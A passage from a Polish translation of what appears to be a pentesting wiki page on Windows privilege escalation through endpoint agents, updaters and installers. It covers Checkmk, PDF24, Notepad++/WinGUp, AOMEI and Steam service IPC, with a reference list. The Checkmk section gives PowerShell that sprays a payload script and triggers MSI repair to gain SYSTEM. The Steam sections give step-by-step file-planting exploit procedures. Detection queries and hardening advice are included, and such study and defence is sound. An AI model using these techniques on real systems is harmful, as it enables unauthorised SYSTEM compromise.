- wzorzec pliku tymczasowego: `cmk_all_<PID>_1.cmd`
- podatne gałęzie: `2.0.0`, `2.1.0`, `2.2.0`
- wyzwalacz: **naprawa** MSI buforowanego pakietu agenta<sup>[[8]](#references)[[9]](#references)</sup>

Praktyczny przepływ pracy:
1. Oszacuj realistyczny zakres identyfikatorów PID na podstawie bieżących identyfikatorów procesów lub PID uruchomionego agenta.
2. Zapisz krótki ładunek **ASCII** `.cmd` (`Set-Content -Encoding Ascii` lub przekierowanie w `cmd.exe`; unikaj zapisu PowerShella w UTF-16 dla plików wsadowych).
3. Rozpyl `C:\Windows\Temp\cmk_all_<PID>_1.cmd` w całym wybranym zakresie i oznacz każdy plik jako tylko do odczytu.
4. Wyzwól naprawę buforowanego pliku MSI, aby usługa uprzywilejowana spróbowała ponownie utworzyć skrypt tymczasowy, a następnie go uruchomiła.<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

Jeśli podatny produkt jest zainstalowany za pomocą Instalatora Windows, przed wyzwoleniem naprawy ustal nazwę produktu odpowiadającą plikowi MSI o losowo wyglądającej nazwie, znajdującemu się w `C:\Windows\Installer`:<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

Uwagi operacyjne:
- `qwinsta` jest przydatne, gdy `msiexec /fa` kończy się niepowodzeniem w nieinteraktywnej powłoce WinRM i trzeba ustalić, czy istniejąca sesja pulpitu lub sesja rozłączona umożliwia prawidłowe uruchomienie naprawy.<sup>[[7]](#references)</sup>
- Ten wzorzec dotyczy również innych agentów punktów końcowych i programów aktualizujących, które **umieszczają tymczasowe skrypty w lokalizacjach z prawem zapisu dla wszystkich, a następnie uruchamiają je jako SYSTEM**. Sprawdź, czy nazwy są przewidywalne, czy brakuje semantyki wyłącznego tworzenia oraz czy można na żądanie uruchomić proces naprawy lub aktualizacji.

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>Naprawa instalatora interaktywnego i konsola z uprawnieniami administratora

PDF24 Creator 11.15.1 ilustruje odrębne ryzyko związane z naprawą MSI: podczas naprawy niestandardowa akcja instalacji drukarki może uruchomić widoczną konsolę z uprawnieniami SYSTEM. Dostawca zmienił instalator MSI w wersji 11.15.2, aby wyeliminować to zachowanie. Starsza wersja produktu to jedynie wskazówka do wstępnej analizy. Sprawdź zarejestrowany lub dostępny pakiet MSI, czy dany użytkownik może rozpocząć naprawę, czy występują podatna niestandardowa akcja i opóźnienie związane z plikiem dziennika oraz czy interaktywny pulpit może ujawnić konsolę. Zgłoszone opóźnienie uzyskano za pomocą blokady oplock na pliku `faxPrnInst.log`; zwykłe prawo zapisu do pliku nie jest jedynym warunkiem dostępu. Nieinteraktywna powłoka, niedostępny pakiet lub załatany instalator mogą przerwać ten łańcuch. Ten problem nie zależy od ustawienia `AlwaysInstallElevated` i różni się od podmiany przewidywalnego skryptu tymczasowego.

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>Zdalne przejęcie łańcucha dostaw za pośrednictwem słabej weryfikacji aktualizacji (WinGUp / Notepad++)

Od czerwca do grudnia 2025 r. napastnicy, którzy przejęli infrastrukturę hostingową obsługującą proces aktualizacji Notepad++, selektywnie dostarczali wybranym ofiarom złośliwe manifesty. Starsze programy aktualizujące oparte na WinGUp nie weryfikowały w pełni autentyczności aktualizacji, więc spreparowana odpowiedź XML mogła przekierować klientów na adresy URL kontrolowane przez napastników. Ponieważ klient akceptował zawartość HTTPS bez sprawdzania zarówno zaufanego łańcucha certyfikatów, jak i prawidłowego podpisu PE pobranego instalatora, ofiary pobierały i uruchamiały trojanizowany plik `update.exe` w formacie NSIS.<sup>[[12]](#references)[[13]](#references)</sup>

Przebieg operacji (bez konieczności lokalnego wykorzystania luki):
1. **Przejęcie infrastruktury**: przejęcie CDN lub hostingu i odpowiadanie na zapytania o aktualizacje metadanymi napastnika wskazującymi złośliwy adres pobierania.
2. **Trojanizowany instalator NSIS**: instalator pobiera i uruchamia ładunek, wykorzystując dwa łańcuchy wykonania:
   - **Własny podpisany plik binarny i ładowanie boczne**: dołączenie podpisanego pliku Bitdefender `BluetoothService.exe` i umieszczenie złośliwego pliku `log.dll` w jego ścieżce wyszukiwania. Po uruchomieniu podpisanego pliku binarnego system Windows ładuje bocznie `log.dll`, która odszyfrowuje i ładuje refleksyjnie backdoora Chrysalis (zabezpieczonego przez Warbird i wykorzystującego haszowanie API w celu utrudnienia wykrywania statycznego).
   - **Wstrzykiwanie kodu powłoki za pomocą skryptu**: NSIS uruchamia skompilowany skrypt Lua, który wykorzystuje interfejsy API Win32 (np. `EnumWindowStationsW`) do wstrzyknięcia kodu powłoki i przygotowania środowiska dla Cobalt Strike Beacon.<sup>[[12]](#references)</sup>

Wskazówki dotyczące utwardzania zabezpieczeń i wykrywania dla dowolnego programu aktualizującego:
- Wymagaj **weryfikacji certyfikatu i podpisu** pobranego instalatora (przypnij certyfikat podpisującego dostawcy, odrzucaj niezgodny CN lub łańcuch certyfikatów) i podpisuj sam manifest aktualizacji (np. za pomocą XMLDSig). Blokuj przekierowania wskazane w manifeście, o ile nie zostały zweryfikowane.
- Traktuj **ładowanie boczne własnego, podpisanego pliku binarnego** jako punkt wyjścia do wykrywania po pobraniu: generuj alerty, gdy podpisany plik EXE dostawcy ładuje bibliotekę DLL o nazwie spoza standardowej ścieżki instalacji (np. Bitdefender ładuje `log.dll` z katalogu Temp/Downloads) oraz gdy program aktualizujący umieszcza w katalogu tymczasowym i uruchamia instalatory z podpisami spoza domeny dostawcy.
- Monitoruj **artefakty charakterystyczne dla złośliwego oprogramowania** zaobserwowane w tym łańcuchu (przydatne jako ogólne punkty wyjścia do analizy): mutex `Global\Jdhfv_1.0.1`, anomalne zapisy `gup.exe` do `%TEMP%` oraz etapy wstrzykiwania kodu powłoki sterowane przez Lua.
- Notepad++ zareagował, wzmacniając WinGUp w wersji 8.8.9 i nowszych: zwracany plik XML jest teraz podpisany (XMLDSig), a nowsze kompilacje wymagają weryfikacji certyfikatu i podpisu pobranego instalatora, zamiast polegać wyłącznie na zabezpieczeniach transportu.<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – sideloading pliku EXE podpisanego przez Bitdefender <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> uruchamianie instalatora innego niż Notepad++</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

Te wzorce można uogólnić na każdy program aktualizujący, który akceptuje niepodpisane manifesty lub nie weryfikuje podpisujących instalatory — przejęcie sieci + złośliwy instalator + sideloading podpisany własnym certyfikatem prowadzą do zdalnego wykonania kodu pod pozorem „zaufanych” aktualizacji.

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>Konfiguracja powiadomień jako drugi wyzwalacz aktualizacji

Program aktualizujący może używać oddzielnych konfiguracji zdalnych do **przygotowania zawartości i wyzwolenia jej wykonania**. Wymaga to kontroli nad konfiguracjami lub ich odpowiedziami; raporty nie wskazują, w jaki sposób uzyskano dostęp do źródła. W przypadku AOMEI plik `down_html.ini` wskazywał adres URL archiwum, wersję (`thrid`) i sumę MD5 (`Val`); atakujący podwyższył wersję oraz zmienił adres URL i odpowiadającą mu sumę kontrolną. Jest to opisane powyżej [naruszenie granicy zaufania metadanych](#2-hijacking-the-update-channel-to-run-code-as-system). Dodatkową ścieżką wykonania był plik `Notifycfg.ini`: kierował on program `ABNotify.exe` tak, by załadował wypakowany plik `upgrade-now.html` przez lokalny adres URL `file:///` w komponencie WebView. Strona automatycznie przechodziła do pliku wykonywalnego w tym samym katalogu, który WebView przekazywał powłoce systemowej. Proces potomny dziedziczył uprawnienia programu powiadamiającego; samo to nie podnosiło jego uprawnień do poziomu SYSTEM.<sup>[[17]](#references)[[18]](#references)</sup>

Google zgłosiło również zmodyfikowany plik `Notifycfg.ini` zawierający ponad 35 000 powtarzających się sekcji zastępczych, które omijały standardową kontrolę wersji tego klienta. Raport nie dowodzi istnienia ogólnego obejścia parsera. Atakujący przywracał zdalne pliki po upływie pięciu–dziesięciu minut, więc zmienioną konfigurację otrzymywali tylko klienci odpytujący w tym przedziale. Ten kanał powiadomień służył również jako odrębna przynęta do [wymuszenia WebDAV/NTLM](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion), która nie wymagała wykonania archiwum.<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>Uruchamianie IPC usługi uprzywilejowanej za pośrednictwem pamięci współdzielonej

Nie poprzestawaj na enumeracji nazwanych potoków. Broker SYSTEM może udostępniać permisywne nazwane **mapowanie pliku** na potrzeby nawiązywania połączenia, a następnie duplikować anonimowe uchwyty potoków do procesu żądającego połączenia. W testowanym rozwiązaniu Steam obiekty `Global\SteamClientService_SharedMemFile` i `Global\SteamClientService_SharedMemLock` koordynują uzgadnianie PID klienta i zdarzenia; usługa zwraca dwa uchwyty potoków, a kolejne żądania z prefiksem długości korzystają z `RunInterface` (`0x01`). DACL mapowania zezwalała klientom na dowolnym poziomie integralności. Wewnętrzny obiekt `CSteamServiceWin32` w pliku `steamclient64.dll` stanowił praktyczny interfejs klienta: odnajdź globalny obiekt właściwy dla danej kompilacji, wywołaj metodę `Connect` z pozycji 0 tabeli vtable, a następnie użyj map interfejsów zamiast ponownie implementować uzgadnianie. Uzyskanie dostępu do IPC jest tylko warunkiem wstępnym; o tym, czy dojdzie do eskalacji, decyduje sposób weryfikacji zaufania przez uprzywilejowany procedurę obsługi.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>Podpisany manifest prowadzi do nieaktualnej listy dozwolonych plików wykonywalnych

`IClientInstallUtils::AddInstallScriptToWhiteList` (pozycja 21) weryfikuje `kvsignatures` podpisanego pliku VDF, ale zapisuje **rozwiniętą ścieżkę pliku wykonywalnego**, a nie niezmienną tożsamość pliku. W przypadku podpisanego wpisu `Run Process`, takiego jak `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`, podaj katalog `%INSTALLDIR%`, do którego użytkownik może zapisywać. Umieść plik wykonywalny zastępujący oryginał dokładnie pod tą rozwiniętą ścieżką, a następnie wywołaj `RunInstallScript` (pozycja 22) z niepodpisanym plikiem VDF, w którym `Process 1` wskazuje ścieżkę z listy dozwolonych. Wpis pozostaje aktywny od wykonania podpisanego skryptu do ponownego uruchomienia usługi; w opisanej implementacji przed uruchomieniem procesu jako SYSTEM nie jest ponownie weryfikowany plik. Dopasuj podstawioną nazwę pliku do rzeczywistego podpisanego wpisu, a nie tylko do kategorii wymagania wstępnego. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>Proces potomny menedżera modułów omija kontrolę podpisu przy bezpośrednim ładowaniu

`IClientModuleManager::LoadModule` (slot 0) akceptuje bajty modułu, jeśli podany identyfikator odpowiada ich CRC32. `CallFunctionAsync` (slot 3) z `flags & 8` wybiera gałąź **procesu potomnego** , a nie gałąź bezpośredniego ładowania refleksyjnego, która weryfikuje podpis Valve. Usługa zapisuje `legacycompat\servicecall_<CRC>.dll` i uruchamia `legacycompat\steamservice.exe /runfunc ...` z katalogu instalacyjnego. Jeśli ten katalog jest zapisywalny przez użytkownika, umieść plik wykonywalny pod drugą z tych ścieżek, załaduj dowolny zbędny moduł o zgodnym CRC i wywołaj metodę asynchroniczną z ustawionym bitem 3. W opisanej kompilacji proces potomny i zapisany na dysku plik DLL nie były uwierzytelniane. Sam moduł nie musi być działającym ładunkiem: to podstawiony plik wykonywalny procesu potomnego uruchamia się jako SYSTEM. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>Sprawdzanie elementów katalogu przed uprzywilejowaną instalacją sterownika

W przypadku pośrednika instalującego sterownik sprawdź, czy weryfikacja katalogu jest powiązana z **dokładnym plikiem INF przekazanym instalatorowi**. W opisanej ścieżce `InstallVrLinkDongleDriver` funkcja `WinVerifyTrust` weryfikuje katalog, a `CryptCATAdminCalcHashFromFileHandle` wyszukuje *co najmniej jeden* pasujący plik w katalogu podanym przez wywołującego, ale usługa uruchamia następnie `pnputil /add-driver ... /install` dla pliku `netrtwlanuval.inf`, nie ustalając, czy ten plik INF jest zamierzonym elementem katalogu. Akceptowany jest katalog płaski lub właściwy dla danej architektury. W związku z tym podpisany katalog zawierający dowolny pasujący plik może przejść słabą kontrolę usługi, nawet jeśli plik INF przekazany uprzywilejowanemu instalatorowi jest inny. Nie zakładaj, że samo to obchodzi zasady Windows dotyczące podpisywania sterowników: pomyślna instalacja nadal zależy od zastępczego pakietu i zasad obowiązujących na hoście. <sup>[[19]](#references)[[20]](#references)</sup>

Usługa zwalnia uchwyty użyte do weryfikacji, zanim `pnputil` otworzy plik INF, tworząc [lukę TOCTOU](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk) prowadzącą do operacji instalacji sterownika, a nie aktualizacji pliku wykonywalnego. Blokada oplock może umożliwić precyzyjne zaplanowanie podmiany między kontrolą a otwarciem pliku przez instalator. Ten sam interfejs IPC udostępnia [przekazywanie wejścia na bezpieczny pulpit](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring) przy odrębnych wymaganiach dotyczących zgody. <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła
- [1] [Informacja o bezpieczeństwie – Netskope Client dla Windows – lokalne podniesienie uprawnień za pomocą nieuczciwego serwera (CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Informacja o bezpieczeństwie Netskope NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – wtyczka Netskope](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – klient/wykorzystanie IPC Netskope](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – włamanie do ASUS DriverHub, MSI Center, Acer Control Centre i Razer Synapse 4](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – Pudełko hakerskie: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – eskalacja uprawnień lokalnych przez zapisywalne pliki w agencie Checkmk](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk nr 16361 – eskalacja uprawnień w agencie Windows](https://checkmk.com/werk/16361)
- [10] [Przykłady PoC sensepost/bloatware-pwn](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – aktorzy sponsorowani przez państwa wykorzystują łańcuch dostaw Notepad++](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – aktualizacja dotycząca incydentu przejęcia infrastruktury](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – obejście poprawki dla CVE-2025-0309 w kliencie Netskope dla Windows](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – odkrywanie błędów eskalacji uprawnień w Lenovo Vantage](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – aktualizator MyReport: od gRPC do SYSTEM](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine Threat Analysis Lab – naruszenie łańcucha dostaw AOMEI Backupper](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google Threat Intelligence Group i Mandiant – badanie krótkotrwałego manipulowania łańcuchem dostaw](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – przekręcenie zaworu](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – przykłady PoC przekręcenia zaworu](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
